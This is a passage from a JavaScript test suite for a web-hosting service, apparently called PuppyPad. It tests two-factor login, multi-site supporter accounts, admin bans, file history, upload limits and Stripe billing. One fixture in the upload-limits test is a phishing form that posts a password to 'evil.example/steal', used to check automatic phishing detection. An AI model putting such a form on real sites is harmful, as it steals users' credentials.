  const other = { cookie: ok.headers['set-cookie'][0].split(';')[0] };
  token = await login();
  assert.equal((await second(token, codes[0].toUpperCase())).status, 302); // recovery code, any case
  token = await login();
  assert.equal((await second(token, codes[0])).status, 401); // each works once

  // an old signup link doesn't skip the code either
  db.prepare("INSERT INTO tokens (token_hash, user_id, kind, expires) VALUES (?, (SELECT id FROM users WHERE username = 'twofa'), 'verify', ?)").run(U.sha('oldlink'), Date.now() + 60000);
  const verify = await req('get', '/verify?token=oldlink');
  assert.equal(verify.headers.location, '/login');
  assert.equal(verify.headers['set-cookie'], undefined);

  // a reset link proves the email, not the phone, and ends logins waiting on their code
  const pending = await login();
  await req('post', '/forgot').type('form').send({ email: 'twofa@example.com' });
  const reset = await req('post', '/reset').type('form').send({ token: lastLink('reset'), password: 'longpassword1' });
  assert.equal(reset.status, 200);
  assert.equal(reset.headers['set-cookie'], undefined);
  assert.equal((await req('get', '/dashboard').set('Cookie', other.cookie)).status, 302);
  assert.equal((await second(pending, codes[3])).status, 400);

  // log back in, turn it off with a recovery code, then log out everywhere
  token = await login();
  const back = await second(token, codes[1]);
  const me = { cookie: back.headers['set-cookie'][0].split(';')[0] };
  me.csrf = (await req('get', '/dashboard').set('Cookie', me.cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  assert.equal((await post(me, '/account/2fa/off', { code: codes[1], password: 'longpassword1' })).status, 400); // already used
  assert.equal((await post(me, '/account/2fa/off', { code: codes[2], password: 'longpassword1' })).status, 302);
  const plain = await req('post', '/login').type('form').send({ username: 'twofa', password: 'longpassword1' });
  assert.equal(plain.headers.location, '/dashboard');
  assert.equal((await post(me, '/account/logout-all', {})).status, 200);
  for (const c of [me.cookie, plain.headers['set-cookie'][0].split(';')[0]]) assert.equal((await req('get', '/dashboard').set('Cookie', c)).status, 302);
});

test('the editor loads CodeMirror and its addons from our own server, cached for good', async () => {
  const m = await member('cmhost');
  const page = (await req('get', '/dashboard/edit?path=index.html').set('Cookie', m.cookie)).text;
  const files = [...page.matchAll(/(?:src|href)="(\/cm\/[^"]+)"/g)].map((x) => x[1]);
  assert.ok(files.some((f) => f.endsWith('/addon/search/search.js')) && files.some((f) => f.endsWith('/addon/edit/closetag.js')));
  assert.doesNotMatch(page, /cdnjs/);
  for (const f of files) {
    const res = await req('get', f);
    assert.equal(res.status, 200, f);
    assert.match(res.headers['cache-control'], /immutable/);
  }
});

test('admin same-IP flag counts other logins once, not a login\'s own extra sites', async () => {
  const boss = await cardBoss();
  const owner = await member('ipowner');
  db.prepare("UPDATE users SET supporter_until = ? WHERE username = 'ipowner'").run(Date.now() + 86400000);
  assert.match((await req('post', '/dashboard/sites/new').set('Cookie', owner.cookie).type('form').send({ _csrf: owner.csrf, username: 'ipowner-two' })).headers.location, /ok=/);
  await member('ipstranger');
  db.prepare("UPDATE users SET signup_ip = '198.51.100.7' WHERE username IN ('ipowner', 'ipowner-two', 'ipstranger')").run();
  const rows = (await req('get', '/admin?q=198.51.100.7').set('Cookie', boss.cookie)).text.split('<tr>');
  const flagOf = (name) => rows.find((r) => r.includes(`>${name}</a>`)).match(/(\d+) other accounts? from this IP/)?.[1];
  assert.equal(flagOf('ipowner'), '1'); // ipstranger is the only other login; ipowner-two is its own login's site
  assert.equal(flagOf('ipowner-two'), '1');
  assert.equal(flagOf('ipstranger'), '1'); // the owner's login counts once, not once per site
});

test('supporters run several sites under one login; free members cannot', async () => {
  const free = await member('freebie');
  const add = (m, username) => req('post', '/dashboard/sites/new').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, username });
  const pick = (m, id) => req('post', '/dashboard/sites/switch').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, id });
  const dash = async () => (await req('get', '/dashboard').set('Cookie', free.cookie)).text;
  assert.match((await add(free, 'freebie-two')).headers.location, /err=/);
  assert.equal(db.prepare('SELECT 1 FROM users WHERE username = ?').get('freebie-two'), undefined);
  db.prepare('UPDATE users SET supporter_until = ? WHERE username = ?').run(Date.now() + 86400000, 'freebie');
  assert.match((await add(free, 'freebie-two')).headers.location, /ok=/);
  const second = db.prepare('SELECT * FROM users WHERE username = ?').get('freebie-two');
  assert.ok(fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'freebie-two', 'index.html')));
  // the extra site is not a login of its own
  assert.equal((await req('post', '/login').type('form').send({ username: 'freebie-two', password: 'longpassword1' })).status, 401);
  await pick(free, second.id);
  assert.match(await dash(), /<b>freebie-two<\/b>/);
  // a lapsed supporter keeps the sites but cannot add more
  db.prepare('UPDATE users SET supporter_until = 1 WHERE username = ?').run('freebie');
  assert.match((await add(free, 'freebie-three')).headers.location, /err=/);
  db.prepare('UPDATE users SET supporter_until = ? WHERE username = ?').run(Date.now() + 86400000, 'freebie');
  for (const username of ['freebie-three', 'freebie-four', 'freebie-five']) {
    assert.match((await add(free, username)).headers.location, /ok=/);
  }
  assert.match((await add(free, 'freebie-six')).headers.location, /err=/);
  db.prepare('UPDATE users SET supporter_until = 1 WHERE username = ?').run('freebie');
  // someone else's site is not switchable
  await member('stranger');
  await pick(free, db.prepare('SELECT id FROM users WHERE username = ?').get('stranger').id);
  assert.match(await dash(), /<b>freebie-two<\/b>/);
  // "log out everywhere" reaches a session that is switched to an extra site
  await req('post', '/account/logout-all').set('Cookie', free.cookie).type('form').send({ _csrf: free.csrf });
  assert.equal((await req('get', '/dashboard').set('Cookie', free.cookie)).status, 302);
});

test('two-factor login shows its real state on an extra site', async () => {
  const m = await member('twofaextra');
  db.prepare('UPDATE users SET supporter_until = ? WHERE username = ?').run(Date.now() + 86400000, 'twofaextra');
  assert.match((await post(m, '/dashboard/sites/new', { username: 'twofaextra-two' })).headers.location, /ok=/);
  const child = db.prepare('SELECT id FROM users WHERE username = ?').get('twofaextra-two');
  assert.equal((await post(m, '/dashboard/sites/switch', { id: child.id })).status, 302);
  const setup = await req('get', '/account/2fa').set('Cookie', m.cookie);
  assert.equal(setup.status, 200);
  const secret = setup.text.match(/name="secret" value="([A-Z2-7]{32})"/)[1];
  const shown = await post(m, '/account/2fa/on', { secret, code: U.totp(secret, Math.floor(Date.now() / 30000)), password: 'longpassword1' });
  assert.equal(shown.status, 200);
  assert.equal(shown.text.match(/<pre>([^<]+)<\/pre>/)[1].split('\n').length, 10);
  assert.ok(db.prepare('SELECT totp_secret FROM users WHERE username = ?').get('twofaextra').totp_secret);
  assert.equal(db.prepare('SELECT totp_secret FROM users WHERE id = ?').get(child.id).totp_secret, '');
  const profile = await req('get', '/site/twofaextra-two').set('Cookie', m.cookie);
  assert.match(profile.text, /Recovery codes left: 10\./);
  assert.doesNotMatch(profile.text, /Turn on two-factor login/);
  const enabled = await req('get', '/account/2fa').set('Cookie', m.cookie);
  assert.equal(enabled.status, 302);
  assert.equal(enabled.headers.location, '/site/twofaextra-two#security');
});

test('extra sites follow their login for admin rights, bans, API keys and deletion', async () => {
  const boss = { cookie: (await req('post', '/login').type('form').send({ username: 'boss', password: 'longpassword1' })).headers['set-cookie'][0].split(';')[0] };
  boss.csrf = (await req('get', '/dashboard').set('Cookie', boss.cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  // an admin switched to an extra site is still an admin
  assert.match((await post(boss, '/dashboard/sites/new', { username: 'boss-two' })).headers.location, /ok=/);
  await post(boss, '/dashboard/sites/switch', { id: db.prepare('SELECT id FROM users WHERE username = ?').get('boss-two').id });
  assert.equal((await req('get', '/admin').set('Cookie', boss.cookie)).status, 200);

  const m = await member('multi');
  db.prepare('UPDATE users SET supporter_until = ? WHERE username = ?').run(Date.now() + 86400000, 'multi');
  for (const username of ['multi-two', 'multi-three']) assert.match((await post(m, '/dashboard/sites/new', { username })).headers.location, /ok=/);
  const id = (name) => db.prepare('SELECT id FROM users WHERE username = ?').get(name).id;
  // a password change switches off the API keys of every site
  db.prepare("UPDATE users SET api_key = 'k' || id WHERE username LIKE 'multi%'").run();
  await post(m, '/account/password', { password: 'longpassword1', new_password: 'longpassword2', confirm_password: 'longpassword2' });
  assert.equal(db.prepare("SELECT COUNT(*) n FROM users WHERE username LIKE 'multi%' AND api_key != ''").get().n, 0);
  // deleting while on an extra site removes only that site and keeps the login signed in
  await post(m, '/dashboard/sites/switch', { id: id('multi-three') });
  assert.match((await post(m, '/dashboard/delete-account', { password: 'longpassword2' })).headers.location, /ok=/);
  assert.equal(db.prepare('SELECT 1 FROM users WHERE username = ?').get('multi-three'), undefined);
  assert.ok(id('multi'));
  assert.equal((await req('get', '/dashboard').set('Cookie', m.cookie)).status, 200);
  // taking down the login takes down its extra sites and ends its sessions; restore brings them back
  await post(m, '/dashboard/sites/switch', { id: id('multi-two') });
  await post(boss, '/admin/ban', { site: 'multi', action: 'ban', reason: 'test' });
  assert.equal((await req('get', '/', 'multi-two.pad.test')).status, 410);
  assert.equal((await req('get', '/dashboard').set('Cookie', m.cookie)).status, 302);
  await post(boss, '/admin/ban', { site: 'multi', action: 'unban' });
  assert.equal(db.prepare("SELECT COUNT(*) n FROM users WHERE username LIKE 'multi%' AND banned = 1").get().n, 0);
  // an extra site taken down on its own stays down through a ban and restore of its login
  await post(boss, '/admin/ban', { site: 'multi-two', action: 'ban', reason: 'phishing' });
  await post(boss, '/admin/ban', { site: 'multi', action: 'ban', reason: 'spam' });
  await post(boss, '/admin/ban', { site: 'multi', action: 'unban' });
  assert.equal((await req('get', '/', 'multi.pad.test')).status, 200);
  assert.equal((await req('get', '/', 'multi-two.pad.test')).status, 410);
  assert.equal(db.prepare('SELECT ban_reason FROM users WHERE username = ?').get('multi-two').ban_reason, 'phishing');
  // while the login is down, none of its sites comes back alone and it makes no new ones
  await post(boss, '/admin/ban', { site: 'multi', action: 'ban', reason: 'spam' });
  assert.match((await post(boss, '/admin/ban', { site: 'multi-two', action: 'unban' })).text, /Restore multi first/);
  assert.equal((await req('get', '/', 'multi-two.pad.test')).status, 410);
  db.prepare('UPDATE users SET banned = 0 WHERE username = ?').run('multi-two'); // as an older release could leave it
  const back = await req('post', '/login').type('form').send({ username: 'multi', password: 'longpassword2' });
  const again = { cookie: back.headers['set-cookie'][0].split(';')[0] };
  again.csrf = (await req('get', '/site/multi').set('Cookie', again.cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  await post(again, '/dashboard/sites/switch', { id: id('multi-two') });
  assert.match(decodeURIComponent((await post(again, '/dashboard/sites/new', { username: 'multi-four' })).headers.location), /took this login down/);
  assert.equal(db.prepare('SELECT 1 FROM users WHERE username = ?').get('multi-four'), undefined);
});

test('only the editor takes big forms; a huge one anywhere else is refused, not held in memory', async () => {
  const big = 'a'.repeat(200 * 1024);
  const login = await req('post', '/login').type('form').send({ username: big, password: 'x' });
  assert.equal(login.status, 413);
  assert.equal((await req('post', '/signup').type('form').send({ username: 'x', email: big })).status, 413);
  const m = await member('bigform');
  const save = await req('post', '/dashboard/save').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'big.html', content: 'b'.repeat(500 * 1024) });
  assert.equal(save.status, 200);
  assert.equal(fs.statSync(path.join(process.env.DATA_DIR, 'sites', 'bigform', 'big.html')).size, 500 * 1024);
});

test('guestbooks and the report queue page through every entry, so none is out of reach', async () => {
  const m = await member('busybook');
  const id = db.prepare('SELECT id FROM users WHERE username = ?').get('busybook').id;
  const add = db.prepare('INSERT INTO guestbook (user_id, name, message, approved, created_at) VALUES (?,?,?,?,?)');
  const held = add.run(id, 'oldest', 'see www.example.com', 0, 1).lastInsertRowid;
  for (let i = 0; i < 520; i++) add.run(id, `n${i}`, `entry ${i}`, 1, 2 + i);
  // visitors: 50 a page, newest first, older pages keep the theme
  const first = await req('get', '/_hw/guestbook?theme=night', 'busybook.pad.test');
  assert.match(first.text, /entry 519/);
  assert.doesNotMatch(first.text, /entry 469\b/);
  assert.match(first.text, /href="\/_hw\/guestbook\?theme=night&amp;page=2"/);
  const last = await req('get', '/_hw/guestbook?page=11', 'busybook.pad.test');
  assert.match(last.text, /entry 0\b/);
  assert.doesNotMatch(last.text, /oldest/); // held entries never show to visitors
  // the owner reaches a held entry older than the newest 500, approves it and lands back on its page
  const page11 = await req('get', '/dashboard/guestbook?page=11').set('Cookie', m.cookie);
  assert.match(page11.text, /approve \(held/);
  const back = await post(m, '/dashboard/guestbook/approve', { id: held, page: 11 });
  assert.equal(back.headers.location, '/dashboard/guestbook?page=11');
  assert.equal(db.prepare('SELECT approved FROM guestbook WHERE id = ?').get(held).approved, 1);
  // the owner page lists a blocked address until it is unblocked
  const signed = add.run(id, 'spammer', 'hi', 1, Date.now()).lastInsertRowid;
  db.prepare("UPDATE guestbook SET ip = '10.66.0.1' WHERE id = ?").run(signed);
  await post(m, '/dashboard/guestbook/block-ip', { id: signed });
  assert.match((await req('get', '/dashboard/guestbook').set('Cookie', m.cookie)).text, /Blocked IPs: 10\.66\.0\.1 /);
  await post(m, '/dashboard/guestbook/unblock-ip', { ip: '10.66.0.1' });
  assert.match((await req('get', '/dashboard/guestbook').set('Cookie', m.cookie)).text, /Blocked IPs: none/);
  // the admin queue pages too
  const boss = { cookie: (await req('post', '/login').type('form').send({ username: 'boss', password: 'longpassword1' })).headers['set-cookie'][0].split(';')[0] };
  boss.csrf = (await req('get', '/dashboard').set('Cookie', boss.cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  db.prepare("UPDATE reports SET status = 'closed'").run();
  const rep = db.prepare("INSERT INTO reports (site, site_id, reason, details, created_at) VALUES ('busybook', (SELECT id FROM users WHERE username = 'busybook'), 'Spam', ?, ?)");
  for (let i = 0; i < 60; i++) rep.run(`report ${i}`, i);
  const queue = await req('get', '/admin?rpage=2').set('Cookie', boss.cookie);
  assert.match(queue.text, /report 0\b/);
  assert.doesNotMatch(queue.text, /report 59\b/);
});

test('file history keeps each save of a text file, puts old versions back and brings deleted files back', async () => {
  const m = await member('historian');
  const user = db.prepare('SELECT * FROM users WHERE username = ?').get('historian');
  const tree = path.join(process.env.DATA_DIR, 'sites', 'historian');
  const H = require('../src/history');
  // commits run in the background after each save; wait until the page shows what is expected
  const until = async (url, re) => {
    for (let i = 0; i < 100; i++) {
      const res = await req('get', url).set('Cookie', m.cookie);
      if (re.test(res.text)) return res;
      await new Promise((r) => setTimeout(r, 50));
    }
    assert.fail(`${url} never matched ${re}`);
  };
  const save = (content) => post(m, '/dashboard/save', { path: 'a.html', content });
  await save('<p>first</p>');
  await until('/dashboard/history/file?path=a.html', /current version/);
  await save('<p>second</p>');
  const page = await until('/dashboard/history/file?path=a.html', /put this version back/);
  const old = page.text.match(/name="v" value="([0-9a-f]{40})"/)[1];
  const view = await req('get', `/dashboard/history/view?path=a.html&v=${old}`).set('Cookie', m.cookie);
  assert.equal(view.text, '<p>first</p>');
  assert.match(view.headers['content-type'], /text\/plain/);
  const back = await post(m, '/dashboard/history/restore', { path: 'a.html', v: old });
  assert.match(back.headers.location, /ok=Restored/);
  assert.equal(fs.readFileSync(path.join(tree, 'a.html'), 'utf8'), '<p>first</p>');
  // the signup's starter page was kept before any edit
  assert.ok((await H.versions(user.id, tree, 'index.html')).length >= 1);
  // deleted files are listed and come back
  await until('/dashboard/history/file?path=a.html', /current version/);
  await post(m, '/dashboard/delete', { path: 'a.html' });
  const gone = await until('/dashboard/history', /<td>a\.html<\/td>/);
  const before = gone.text.match(/name="v" value="([0-9a-f]{40})"/)[1];
  // the file's own page lists only versions that hold it, each one viewable
  for (const v of await H.versions(user.id, tree, 'a.html')) assert.ok(await H.show(user.id, tree, v.sha, 'a.html'));
  await post(m, '/dashboard/history/restore', { path: 'a.html', v: before });
  assert.equal(fs.readFileSync(path.join(tree, 'a.html'), 'utf8'), '<p>first</p>');
  // pictures are not kept, and nobody reads another site's versions or a made-up one
  await upload(m, 'cat.png', 'png');
  assert.equal((await req('get', '/dashboard/history/file?path=cat.png').set('Cookie', m.cookie)).status, 400);
  assert.equal((await req('get', '/dashboard/history/view?path=a.html&v=HEAD').set('Cookie', m.cookie)).status, 404);
  // trimming forgets versions older than the cutoff but always keeps the newest, and keeps the repository small
  await until('/dashboard/history/file?path=a.html', /current version/);
  await H.trim(user.id, tree, { since: Date.now() + 1000, maxBytes: 1 << 20 });
  const left = await H.versions(user.id, tree, 'a.html');
  assert.equal(left.length, 1);
  assert.equal((await H.show(user.id, tree, left[0].sha, 'a.html')).toString(), '<p>first</p>');
  assert.equal((await H.versions(user.id, tree, 'cat.png')).length, 0);
  // a removal waits for a commit still running instead of failing under it, and nothing comes back after
  const scratch = fs.mkdtempSync(path.join(os.tmpdir(), 'puppypad-scratch-'));
  fs.writeFileSync(path.join(scratch, 'a.html'), 'x');
  try {
    const saving = H.record(999999, scratch, 'late save');
    await H.remove(999999);
    await saving;
    assert.ok(!H.exists(999999));
  } finally { fs.rmSync(scratch, { recursive: true, force: true }); }
  // a restore whose session ends while it waits on the history queue writes nothing
  await save('<p>third</p>');
  const login = await req('post', '/login').type('form').send({ username: 'historian', password: 'longpassword1' });
  const other = { cookie: login.headers['set-cookie'][0].split(';')[0] };
  other.csrf = (await req('get', '/dashboard').set('Cookie', other.cookie)).text.match(/name="_csrf" value="([^"]+)"/)[1];
  const show = H.show;
  H.show = (...a) => { db.prepare('DELETE FROM sessions WHERE token_hash = ?').run(U.sha(other.cookie.split('=')[1])); return show(...a); };
  try {
    const late = await post(other, '/dashboard/history/restore', { path: 'a.html', v: left[0].sha });
    assert.equal(late.headers.location, '/login');
  } finally { H.show = show; }
  assert.equal(fs.readFileSync(path.join(tree, 'a.html'), 'utf8'), '<p>third</p>');
  // deleting the account deletes its history, in the background
  await post(m, '/dashboard/delete-account', { password: 'longpassword1' });
  for (let i = 0; i < 100 && H.exists(user.id); i++) await new Promise((r) => setTimeout(r, 50));
  assert.ok(!H.exists(user.id));
});

test('supporters get bigger limits and any file type; when support lapses nothing is deleted', async () => {
  const m = await member('bigdog');
  const big = Buffer.alloc(1.5 * 1048576, 65);
  const api = (path) => req('get', path);
  assert.match((await upload(m, 'tool.exe', 'MZ')).text, /tool\.exe \(name or file type not allowed\)/);
  assert.equal((await upload(m, 'big.png', big)).status, 400); // over the free 1 MB file limit
  db.prepare('UPDATE users SET supporter_until = ? WHERE username = ?').run(Date.now() + 86400000, 'bigdog');
  assert.match((await upload(m, 'tool.exe', 'MZ')).text, /Uploaded 1 file/);
  assert.match((await upload(m, 'big.png', big)).text, /Uploaded 1 file/);
  const dash = (await req('get', '/dashboard').set('Cookie', m.cookie)).text;
  assert.match(dash, /of 3 MB/);
  assert.match(dash, /data-max="2097152"/); // the drag-and-drop uploader checks sizes against the supporter limit too
  // a supporter's rarer page types are still checked for phishing
  await upload(m, 'login.xhtml', '<form action="https://evil.example/steal"><input type="password" name="pw"> verify your account</form>');
  assert.match(db.prepare("SELECT details FROM reports WHERE site = 'bigdog' AND reason = 'Auto-flag'").get().details, /^login\.xhtml:/);
  // the CLI reads its limits from the API
  const key = (await req('post', '/dashboard/api').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, action: 'new', password: 'longpassword1' })).text.match(/<pre>([^<]+)<\/pre>/)[1];
  const site = (await api('/api/site').set('Authorization', `Bearer ${key}`)).body;
  assert.equal(site.any_type, true);
  assert.equal(site.quota_bytes, 3 * 1048576);
  assert.equal(site.max_file_bytes, 2 * 1048576);
  // lapsed: the files stay, but nothing new goes in while the site is over the free quota
  db.prepare('UPDATE users SET supporter_until = ? WHERE username = ?').run(Date.now() - 1000, 'bigdog');
  assert.ok(fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'bigdog', 'big.png')));
  assert.equal((await req('get', '/big.png', 'bigdog.pad.test')).status, 200);
  assert.match((await upload(m, 'note.txt', 'hi')).text, /note\.txt \(over your 1 MB limit\)/);
  assert.equal((await api('/api/site').set('Authorization', `Bearer ${key}`)).body.any_type, false);
  // and any file that is there can still be deleted
  await req('post', '/dashboard/delete').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, path: 'tool.exe' });
  assert.ok(!fs.existsSync(path.join(process.env.DATA_DIR, 'sites', 'bigdog', 'tool.exe')));
});

test('multipart requests still need CSRF protection for checkout and the billing portal', async () => {
  const m = await member('billing-csrf');
  for (const url of ['/dashboard/support', '/dashboard/support/portal']) {
    const res = await req('post', url).set('Cookie', m.cookie).field('plan', 'monthly');
    assert.equal(res.status, 403, url);
  }
});

test('supporting through Stripe: checkout, webhook, flair, billing portal and lapse', async () => {
  const m = await member('goodboy');
  const signer = new Stripe('sk_test_fake').webhooks;
  const hook = (type, object, secret = 'whsec_test') => {
    const payload = JSON.stringify({ id: `evt_${type}`, object: 'event', type, data: { object } });
    return req('post', '/stripe/webhook').set('Content-Type', 'application/json')
      .set('Stripe-Signature', signer.generateTestHeaderString({ payload, secret })).send(payload);
  };
  // Stripe now holds sub as it is, and sends an event about it
  const subHook = (type, sub) => { fake.subs = fake.subs.filter((o) => o.id !== sub.id).concat(sub); return hook(type, sub); };
  const row = () => db.prepare('SELECT * FROM users WHERE username = ?').get('goodboy');
  const page = await req('get', '/dashboard/support').set('Cookie', m.cookie);
  assert.match(page.text, /Become a supporter/);
  assert.match(page.headers['content-security-policy'], /form-action 'self' https:\/\/checkout\.stripe\.com/);
  assert.match((await req('get', '/dashboard').set('Cookie', m.cookie)).text, /href="\/dashboard\/support"/);
  const go = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  assert.equal(go.status, 303);
  assert.equal(go.headers.location, 'https://checkout.stripe.com/c/pay/test');
  const call = stripeCalls.at(-1);
  const cus = row().stripe_customer_id;
  assert.match(cus, /^cus_test/); // made before checkout, so every try finds the same customer
  assert.equal(call.client_reference_id, String(row().id));
  assert.equal(call.customer, cus);
  assert.deepEqual(call.line_items, [{ price: 'price_test', quantity: 1 }]);
  assert.deepEqual(call.subscription_data.billing_mode, { type: 'flexible' });
  // a second try before paying reopens the same checkout instead of starting a second subscription
  fake.open.push({ id: 'cs_open', customer: cus, url: 'https://checkout.stripe.com/c/pay/open', line_items: { data: [{ price: { id: 'price_test' } }] } });
  const again = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  assert.equal(again.headers.location, 'https://checkout.stripe.com/c/pay/open');
  fake.open = [];
  // paid, but the webhook hasn't arrived: no second checkout either
  fake.subs.push({ id: 'sub_1', customer: cus, status: 'active' });
  assert.equal((await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf })).status, 409);

  // forged or unsigned webhooks change nothing
  const before = row().supporter_until;
  assert.equal((await hook('customer.subscription.created', { id: 'sub_1', customer: cus, status: 'active', metadata: {}, items: { data: [{ current_period_end: 2e9 }] } }, 'whsec_wrong')).status, 400);
  assert.equal(row().supporter_until, before);
  assert.equal((await hook('checkout.session.completed', { customer: cus, client_reference_id: String(row().id) })).status, 200);
  assert.equal(row().stripe_customer_id, cus);
  const end = Math.floor(Date.now() / 1000) + 30 * 86400;
  const live = { id: 'sub_1', customer: cus, status: 'active', metadata: {}, items: { data: [{ current_period_end: end }] } };
  await subHook('customer.subscription.created', live);
  assert.ok(row().supporter_until > end * 1000);

  // flair wherever the name shows, and the count on the home page
  assert.match((await req('get', '/site/goodboy')).text, /class="pic supporter"/);
  assert.match((await req('get', '/site/goodboy')).text, /alt="PuppyPad supporter"/);
  assert.match((await req('get', '/')).text, /kept running by \d+ supporters?/);
  assert.equal((await req('get', '/img/supporter.svg')).status, 200);
  assert.match((await req('get', '/dashboard/support').set('Cookie', m.cookie)).text, /You are a supporter until/);
  // already supporting: no second subscription, but the billing portal
  assert.equal((await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf })).status, 409);
  const portal = await req('post', '/dashboard/support/portal').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  assert.equal(portal.headers.location, 'https://billing.stripe.com/p/session/test');
  assert.equal(stripeCalls.at(-1).customer, cus);

  // a failed renewal: Stripe moves the period on anyway, but the perks only last the grace days past the paid one
  const renewed = Math.floor(Date.now() / 1000) - 5 * 86400;
  await subHook('customer.subscription.updated', { ...live, status: 'past_due', items: { data: [{ current_period_start: renewed, current_period_end: renewed + 30 * 86400 }] } });
  assert.equal(row().supporter_until, (renewed + 3 * 86400) * 1000);
  await subHook('customer.subscription.updated', live); // the retry went through
  assert.ok(row().supporter_until > end * 1000);

  // cancelled: the perks and the flair stop at once
  await subHook('customer.subscription.deleted', { ...live, status: 'canceled' });
  assert.ok(row().supporter_until <= Date.now());
  // an older event arriving late can't bring the perks back: what Stripe holds now wins
  await hook('customer.subscription.updated', live);
  assert.ok(row().supporter_until <= Date.now());
  assert.doesNotMatch((await req('get', '/site/goodboy')).text, /alt="PuppyPad supporter"/);
  assert.match((await req('get', '/dashboard/support').set('Cookie', m.cookie)).text, /Your support ended/);
  // a subscription lands only on the login holding its customer; metadata naming a member is not enough
  await member('latepup');
  const pupId = db.prepare('SELECT id FROM users WHERE username = ?').get('latepup').id;
  await subHook('customer.subscription.created', { id: 'sub_2', customer: 'cus_2', status: 'active', metadata: { user_id: String(pupId) }, items: { data: [{ current_period_end: end }] } });
  assert.equal(db.prepare('SELECT supporter_until FROM users WHERE id = ?').get(pupId).supporter_until, 0);

  // deleting the login cancels its live subscription first (one the webhooks haven't reported yet too), and keeps the account if Stripe can't be reached
  fake.subs.push({ id: 'sub_3', customer: cus, status: 'active' });
  const del = () => req('post', '/dashboard/delete-account').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, password: 'longpassword1' });
  fake.fail = true;
  assert.equal((await del()).status, 502);
  assert.ok(row());
  fake.fail = false;
  assert.equal((await del()).status, 200);
  assert.deepEqual(fake.cancelled, ['sub_3']);
  assert.equal(row(), undefined);

  // the terms and the privacy page say what supporting means and who takes the money
  assert.match((await req('get', '/rules')).text, /id="supporter-terms"/);
  assert.match((await req('get', '/privacy')).text, /processed by Stripe/);
});

test('supporter checkout searches all pages before reusing or expiring open sessions', async () => {
  const m = await member('paged-checkout');
  const cus = 'cus_paged';
  db.prepare('UPDATE users SET stripe_customer_id = ? WHERE username = ?').run(cus, 'paged-checkout');
  const open = (id, price, customer = cus) => ({ id, customer, url: `https://checkout.stripe.com/c/pay/${id}`, line_items: { data: [{ price: { id: price } }] } });
  const others = Array.from({ length: 101 }, (_, i) => open(`cs_other_${i}`, 'price_test_year'));
  const matching = open('cs_matching', 'price_test');
  const unrelated = open('cs_unrelated', 'price_test_year', 'cus_unrelated');
  const checkout = () => req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, plan: 'monthly' });
  fake.open = [unrelated, ...others, matching];
  try {
    const before = stripeCalls.length;
    const reused = await checkout();
    assert.equal(reused.status, 303);
    assert.equal(reused.headers.location, matching.url);
    assert.deepEqual(fake.open, [unrelated, ...others, matching]);
    assert.equal(stripeCalls.length - before, 2); // only subscriptions and sessions listed; no expiry or creation

    fake.open = [unrelated, ...others];
    const start = stripeCalls.length;
    const created = await checkout();
    assert.equal(created.status, 303);
    assert.equal(created.headers.location, 'https://checkout.stripe.com/c/pay/test');
    assert.deepEqual(fake.open, [unrelated]);
    assert.deepEqual(stripeCalls.slice(start + 2, -1), others.map((o) => o.id));
    assert.deepEqual(stripeCalls.at(-1).line_items, [{ price: 'price_test', quantity: 1 }]);
  } finally {
    fake.open = [];
  }
});

test('supporter checkout offers the monthly and the yearly price', async () => {
  const signup = await req('post', '/signup').type('form').send({
    username: 'choosey', email: 'choosey@example.com', password: 'longpassword1', agree: '1', plan: 'annual',
  });
  assert.equal(signup.status, 200);
  const verified = await req('get', `/verify?token=${lastLink('verify')}`);
  assert.equal(verified.headers.location, '/dashboard/support');
  const cookie = verified.headers['set-cookie'][0].split(';')[0];
  const page = await req('get', '/dashboard/support').set('Cookie', cookie);
  const m = { cookie, csrf: page.text.match(/name="_csrf" value="([^"]+)"/)[1] };
  assert.match(page.text, /Become a supporter — monthly/);
  assert.match(page.text, /name="plan" value="annual"><button>Continue to Stripe/);
  // the yearly button checks out at the yearly price
  const yr = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, plan: 'annual' });
  assert.equal(yr.status, 303);
  assert.equal(yr.headers.location, 'https://checkout.stripe.com/c/pay/test');
  assert.deepEqual(stripeCalls.at(-1).line_items, [{ price: 'price_test_year', quantity: 1 }]);
  // no plan in the post (the old single-button form) still checks out at the monthly price
  const mo = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf });
  assert.equal(mo.status, 303);
  assert.deepEqual(stripeCalls.at(-1).line_items, [{ price: 'price_test', quantity: 1 }]);
  const end = Math.floor(Date.now() / 1000) + 365 * 86400;
  const cus = db.prepare('SELECT stripe_customer_id FROM users WHERE username = ?').get('choosey').stripe_customer_id;
  // an open monthly checkout is reused for monthly, but replaced when the member picks yearly
  fake.open.push({ id: 'cs_mo', customer: cus, url: 'https://checkout.stripe.com/c/pay/mo', line_items: { data: [{ price: { id: 'price_test' } }] } });
  const same = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, plan: 'monthly' });
  assert.equal(same.headers.location, 'https://checkout.stripe.com/c/pay/mo');
  const sw = await req('post', '/dashboard/support').set('Cookie', m.cookie).type('form').send({ _csrf: m.csrf, plan: 'annual' });
  assert.equal(sw.headers.location, 'https://checkout.stripe.com/c/pay/test');
  assert.deepEqual(fake.open, []);
  assert.deepEqual(stripeCalls.at(-1).line_items, [{ price: 'price_test_year', quantity: 1 }]);
  // the webhook still just follows the subscription: a yearly one sets supporter_until a year out
  const signer = new Stripe('sk_test_fake').webhooks;
  const hook = (type, object, secret = 'whsec_test') => {
